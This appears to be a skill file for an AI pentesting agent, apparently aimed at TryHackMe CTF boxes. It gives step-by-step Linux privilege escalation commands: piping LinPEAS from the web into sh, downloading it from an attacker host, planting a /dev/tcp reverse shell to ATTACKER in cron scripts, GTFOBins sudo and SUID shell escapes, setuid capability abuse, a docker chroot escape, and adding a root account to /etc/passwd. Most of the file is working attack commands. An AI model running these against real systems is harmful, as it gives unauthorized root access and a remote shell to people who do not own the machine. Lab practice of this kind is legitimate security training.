# Skill: /privesc — Phase 5 Privilege Escalation

## Trigger
User types `/privesc` or agent has user shell and needs root.

## Prerequisites
- Stable shell on target
- Phase = POST_EXPLOIT

---

## Step 1: Auto-Enum (Always Run First)

```bash
# Upload + run LinPEAS
curl -s https://linpeas.sh | sh 2>/dev/null | tee /tmp/lpe.txt

# Or if no internet: transfer via python HTTP server
# Attacker: python3 -m http.server 8080
# Target:   wget http://ATTACKER:8080/linpeas.sh -O /tmp/lpe.sh && sh /tmp/lpe.sh
```

Save output: `cat /tmp/lpe.txt` → agent reads and extracts findings.

---

## Step 2: Parse LinPEAS for Quick Wins

Agent reads linpeas output and checks these sections IN ORDER:

1. **Yellow/Red highlighted lines** → highest probability vectors
2. **Sudo version** → CVE-2021-4034 (pkexec), CVE-2021-3156 (heap overflow)
3. **SUID/SGID** → any non-standard binary
4. **Interesting files** → passwords in configs, SSH keys
5. **Network** → localhost services (MySQL, Redis, internal APIs)
6. **Cron** → writable scripts

---

## Step 3: Execute Privesc

### Sudo GTFOBins
```bash
sudo -l
# Find NOPASSWD binary → check https://gtfobins.github.io/
# Example - vim:
sudo vim -c ':!/bin/bash'
# Example - find:
sudo find . -exec /bin/bash \;
# Example - python:
sudo python3 -c 'import os; os.system("/bin/bash")'
```

### SUID Binary
```bash
find / -perm -4000 -type f 2>/dev/null
# Example - bash SUID:
bash -p  # gives effective root
# Example - find SUID:
find . -exec /bin/bash -p \; -quit
```

### Writable Cron Script
```bash
ls -la /etc/cron.d/ /etc/crontab /var/spool/cron/
# If script is world-writable:
echo "bash -i >& /dev/tcp/ATTACKER/9001 0>&1" >> /path/to/cron_script.sh
# Start listener: nc -lvnp 9001
```

### Capabilities
```bash
getcap -r / 2>/dev/null
# python3 cap_setuid:
python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
# perl cap_setuid:
perl -e 'use POSIX (setuid); setuid(0); exec "/bin/bash";'
```

### Docker Escape
```bash
id  # docker group?
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### Writable /etc/passwd
```bash
ls -la /etc/passwd
# If writable:
openssl passwd -1 -salt xyz pwned123
echo "phantom:$HASH:0:0:root:/root:/bin/bash" >> /etc/passwd
su phantom  # password: pwned123
```

---

## Step 4: Get Root Flag

```bash
find / -name root.txt 2>/dev/null
cat /root/root.txt

# THM: flags are not always root.txt — search broadly and grep for THM{} format
find / -iname '*flag*' 2>/dev/null
grep -raE 'THM\{[^}]+\}' /root /home /var/www 2>/dev/null
```
THM flags may live in web roots, app dirs, or DBs and follow the `THM{...}` format.
Record task answers: `python3 tools/state.py answer <task> "<question>" "<value>"`.

---

## State Update

```bash
python3 tools/state.py flag root "$(cat /root/root.txt)"
python3 tools/state.py phase COMPLETE
```

---

## Wiki Update

Append to `wiki/sessions/SESSION.md`:
```markdown
## PrivEsc: [VECTOR_NAME]
- Discovered: sudo -l showed /usr/bin/vim NOPASSWD
- Exploited: sudo vim -c ':!/bin/bash'
- Result: root shell
- Root flag: [value]
```

If new technique: create `wiki/techniques/TECHNIQUE_NAME.md`.
